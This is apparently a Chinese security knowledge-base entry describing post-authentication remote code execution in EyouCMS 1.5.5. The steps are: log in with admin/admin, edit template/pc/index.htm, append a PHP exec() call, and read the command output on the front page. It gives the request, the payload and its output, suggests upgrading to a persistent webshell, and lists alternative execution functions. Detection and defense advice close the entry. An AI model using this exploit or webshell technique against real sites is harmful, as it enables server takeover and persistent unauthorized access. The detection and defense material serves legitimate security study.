---
id: web-php-rce-eyoucms-backend-template-php-exec-webshell
title: 易优CMS 后台模板编辑写入 <?=exec()?>：template/pc/index.htm 末尾注 PHP 执行命令
type: scenario
domain: web
path: web/php/rce
technique: eyoucms-backend-template-php-exec
tags:
- php
- eyoucms
- cms
- template
- backend
- rce
- webshell
- exec
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
affected_versions: eyoucms1.5.5
verification:
  verified_by: V1050
  verified_at: '2026-12-10T18:55:26+08:00'
  notes: 已对照原文全文与图01-10核对：弱口令admin/admin进后台、模板管理GET /admin.php?s=/Template/index、template/pc/index.htm末尾追加<?=exec(whoami);、前台回显nt authority\iusr均与原文及截图一致；affected_versions eyoucms1.5.5按原文AI查询标注保留且卡内已注明未独立核实；dedup仅related非同链；未复跑
url: /docs/web/php/rce/web-php-rce-eyoucms-backend-template-php-exec-webshell/
draft: false
kb_aliases:
- 易优CMS 后台 getshell
- eyoucms 模板 RCE
- template/pc/index.htm
- 后台模板管理命令执行
- <?=exec('whoami')
- 易优CMS 1.5.5 任意命令执行
---

## 一句话结论

拿到易优CMS 后台管理员权限后，进入模板管理编辑前台模板 `template/pc/index.htm`，在文件末尾追加 `<?=exec('whoami');` 并保存，访问前台页面即可执行系统命令（原文实测回显 `nt authority\iusr`）；本质是后台模板编辑器允许向被 PHP 解析的模板文件写入 PHP 代码，后台管理员权限因此直接升级为服务器 RCE（原文经无问 AI 查询给出 1.5.5 的复现路径）。

## 原理

- 易优CMS 的前台模板以 `.htm` 文件存放在 `template/pc/` 等目录，由 PHP 模板渲染流程包含解析；后后台模板管理（`/admin.php?s=/Template/index`）提供在线编辑模板文件的功能。
- 若编辑器未过滤 PHP 标签、模板目录可写，则写入的 `<?= ... ?>`（echo 短标签）会在模板渲染时被 PHP 引擎执行；`exec('whoami')` 即调用系统命令并把输出回显到页面。`<?=` 之后的语句即使省略 `?>` 结束标签（文件末尾）PHP 仍按有效代码解析。
- 原文路径：信息收集找到后台并用弱口令 `admin/admin` 登录 → 进入模板管理 → 编辑 `template/pc/index.htm`，在 `</html>` 之后追加 `<?=exec('whoami');` → 访问前台页面，回显 `nt authority\iusr`（Windows IIS 应用池用户），证明命令执行成功。
- 为什么成立：模板文件本身就是被 PHP 解释执行的代码载体，模板编辑器只是“写文件”的通道；安全边界完全落在“后台管理员”这一层，而该后台可用弱口令拿下，于是低成本的账号接管直接变成任意命令执行。
- 与文件上传 getshell 相比，此手法不新增文件、不改扩展名，直接污染既有模板，隐蔽性和持久性更强（模板未恢复前每访问前台都执行）。

## 触发条件

- 已取得易优CMS 后台管理员权限（弱口令、默认口令或后台登录绕过等）。
- 后台模板管理功能可访问、模板目录可写，且模板编辑未过滤 `<?php`/`<?=` 等 PHP 标签。
- 站点前台使用被修改的模板（原文为 `template/pc/index.htm` 对应的 PC 前台模板组）。
- 原文标注受影响版本为 eyoucms1.5.5（来自 AI 查询结果）；该后台模板编辑能力可能不限于此版本，需按目标实际版本核实。

## 利用步骤

1. 登录后台管理系统（原文弱口令 `admin/admin`；后台入口与登录绕过可参考同产品后台登录相关手法）。
2. 进入模板管理，打开模板编辑接口：
   ```text
   GET /admin.php?s=/Template/index HTTP/1.1
   Host: target.com
   ```
3. 选择前台模板 `template/pc/index.htm`，在文件末尾（`</html>` 之后）追加：
   ```php
   <?=exec('whoami');
   ```
4. 保存模板，访问站点前台页面，页面回显命令输出（原文为 `nt authority\iusr`）。
5. 替换为所需命令或写入一句话/加密 Webshell 载荷以维持访问；验证后恢复模板，避免留下持久化改动。

## PoC

```text
# 修改 template/pc/index.htm 末尾
</html>
<?=exec('whoami');
```

```text
# 访问前台首页后回显
nt authority\iusr
```

说明：原文按 AI 给出的复现步骤在目标上实测成功（模板管理入口 `/admin.php?s=/Template/index`、追加 `<?=exec('whoami');`、前台回显 `nt authority\iusr`）；版本 1.5.5 为原文查询标注，未独立核实，本库未复跑。

## 变体与关联

- 变体：执行函数换成 `system`/`shell_exec`/`passthru`/`assert`/`eval`，或用 `<?php ... ?>` 完整标签、POST 参数承载代码做成一句话。
- 变体：后台其他可写入口（模板新建/上传、插件安装、数据库备份恢复）同样可落地 PHP 代码。
- 关联：[[web-php-eyoucms-get-token-session-name-intval-md5-admin-bypass]]（同产品后台登录绕过，可作为本链前置）、[[web-php-rce-dedecms-backend-template-runphp-eval-webshell]]（其他 CMS 后台模板编辑 getshell 的同类手法）。
- 边界：后台禁用模板编辑或过滤 PHP 标签、模板目录只读、后台强口令且无登录绕过时链路不可达；仅获得后台普通低权限账号且无模板权限时也不成立。

## 检测与防御

- 检测：模板文件内容出现 `<?=`/`<?php`、`exec`/`system`/`shell_exec`、`$_POST`/`$_GET` 等特征；模板文件修改时间异常；后台 `/admin.php?s=/Template` 编辑请求；前台页面出现系统命令回显或异常 POST 访问。
- 防御：后台强口令 + 登录限制（验证码、IP 白名单、失败锁定）；模板编辑器禁用 PHP 标签、限制可编辑文件白名单；模板目录文件完整性监控与告警；最小化后台入口暴露，升级到官方修复版本。
